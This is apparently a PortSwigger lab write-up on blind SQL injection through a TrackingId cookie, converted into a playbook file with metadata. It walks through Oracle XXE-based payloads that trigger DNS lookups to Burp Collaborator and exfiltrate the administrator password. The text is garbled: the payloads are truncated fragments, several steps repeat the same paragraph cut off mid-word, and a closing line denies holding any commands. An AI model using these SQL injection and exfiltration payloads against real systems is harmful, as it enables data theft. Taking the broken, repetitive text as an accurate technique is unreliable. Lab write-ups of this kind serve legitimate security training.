---
id: challenge-blind-sql-injection-with-out-of-band-interaction-f7f583
name: Blind SQL injection with out-of-band interaction
description: Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Blind SQL injection with out-of-band data exfiltration! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆
category: web
triggers: [blind sql injection with out-of-band interaction, sql_injection, unknown, blind, sql, injection, out-of-band, interaction]
tools: [burpsuite]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-ced3f6371fb8
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Blind SQL injection with out-of-band interaction

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-ced3f6371fb8.json` (`TECH-E47551B91EFA8069`)
**Source validation:** `imported`

## When to use

- Blind SQL injection with out-of-band interaction
- sql_injection
- Unknown

## Steps

### 1. Exploitation

Home page: Cookies: When we go to /, it'll set a new cookie called TrackingId. This looks like a tracking cookie for analytics. The SQL query may looks like this: That being said, we can try to perform SQL injection. To do so, I'll try to trigger an SQL query error: However, it seems like we don't recieve any response when we modified the tracking cookie. Maybe carries out the SQL query asynchronously? The application continues processing the user's request in the original thread, and uses anoth Documented artifact: SELECT TrackingId FROM tracking WHERE TrackingId = ''

**Expected:** returns any data, or on whether a database error occurs, or on the time taken to execute the query.

### 2. Blind SQL injection with DNS lookup

In the PortSwigger's SQL injection cheat sheet, there's a DNS lookup payloads: Since we don't know which DBMS (Database Management System) is using, we need to try them all one by one. First, go to Burp Suite's Collaborator and click "Copy to clipboard": Then, we'll try Oracle XXE vulnerability to trigger a DNS lookup: Payload: The SQL query may become: Let's send the payload! Note: The payload needs to be URL encoded. Burp Suite's Collaborator: We've recieved 4 DNS lookups! Which means the Trac Documented artifact: SELECT EXTRACTVALUE(xmltype(' %remote;]>'),'/l') FROM dual

### 3. Blind SQL injection with DNS lookup (command 2)

In the PortSwigger's SQL injection cheat sheet, there's a DNS lookup payloads: Since we don't know which DBMS (Database Management System) is using, we need to try them all one by one. First, go to Burp Suite's Collaborator and click "Copy to clipboard": Then, we'll try Oracle XXE vulnerability to trigger a DNS lookup: Payload: The SQL query may become: Let's send the payload! Note: The payload needs to be URL encoded. Burp Suite's Collaborator: We've recieved 4 DNS lookups! Which means the Trac Documented artifact: 1G73QrMQUaCdamOl' UNION SELECT EXTRACTVALUE(xmltype(' %remote;]>'),'/l') FROM dual--

### 4. Blind SQL injection with DNS lookup (command 3)

In the PortSwigger's SQL injection cheat sheet, there's a DNS lookup payloads: Since we don't know which DBMS (Database Management System) is using, we need to try them all one by one. First, go to Burp Suite's Collaborator and click "Copy to clipboard": Then, we'll try Oracle XXE vulnerability to trigger a DNS lookup: Payload: The SQL query may become: Let's send the payload! Note: The payload needs to be URL encoded. Burp Suite's Collaborator: We've recieved 4 DNS lookups! Which means the Trac Documented artifact: SELECT TrackingId FROM tracking WHERE TrackingId = '1G73QrMQUaCdamOl' UNION SELECT EXTRACTVALUE(xmltype(' %remote;]>'),'/l') FROM dual--'

### 5. Dectecting blind SQL injection with DNS lookup (command 2)

In the PortSwigger's SQL injection cheat sheet, there's a DNS lookup payloads: Since we don't know which DBMS (Database Management System) is using, we need to try them all one by one. First, go to Burp Suite's Collaborator and click "Copy to clipboard": Then, we'll try Oracle XXE vulnerability to trigger a DNS lookup: Payload: The SQL query may become: Let's send the payload! Note: The payload needs to be URL encoded. Burp Suite's Collaborator: We've recieved 4 DNS lookups! Which means the Trac Documented artifact: UtpAUCPaD1W1twLc' UNION SELECT EXTRACTVALUE(xmltype(' %remote;]>'),'/l') FROM dual--

### 6. Dectecting blind SQL injection with DNS lookup (command 3)

In the PortSwigger's SQL injection cheat sheet, there's a DNS lookup payloads: Since we don't know which DBMS (Database Management System) is using, we need to try them all one by one. First, go to Burp Suite's Collaborator and click "Copy to clipboard": Then, we'll try Oracle XXE vulnerability to trigger a DNS lookup: Payload: The SQL query may become: Let's send the payload! Note: The payload needs to be URL encoded. Burp Suite's Collaborator: We've recieved 4 DNS lookups! Which means the Trac Documented artifact: SELECT TrackingId FROM tracking WHERE TrackingId = 'UtpAUCPaD1W1twLc' UNION SELECT EXTRACTVALUE(xmltype(' %remote;]>'),'/l') FROM dual--'

### 7. Data exfiltration via blind SQL injection with DNS lookup

Having confirmed a way to trigger out-of-band interactions, you can then use the out-of-band channel to exfiltrate data from the vulnerable application. In the PortSwigger's SQL injection cheat sheet, there's a DNS lookup with data exfiltration payloads: Since we found the DBMS is Oracle, we can use Oracle's payload: Then, in the lab background, there's a table called users, with columns called username and password. To exfiltrate administrator user's password, we can use the following payload: Documented artifact: SELECT EXTRACTVALUE(xmltype(' %remote;]>'),'/l') FROM dual

### 8. Data exfiltration via blind SQL injection with DNS lookup (command 2)

Having confirmed a way to trigger out-of-band interactions, you can then use the out-of-band channel to exfiltrate data from the vulnerable application. In the PortSwigger's SQL injection cheat sheet, there's a DNS lookup with data exfiltration payloads: Since we found the DBMS is Oracle, we can use Oracle's payload: Then, in the lab background, there's a table called users, with columns called username and password. To exfiltrate administrator user's password, we can use the following payload: Documented artifact: UtpAUCPaD1W1twLc' UNION SELECT EXTRACTVALUE(xmltype(' %remote;]>'),'/l') FROM dual--

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
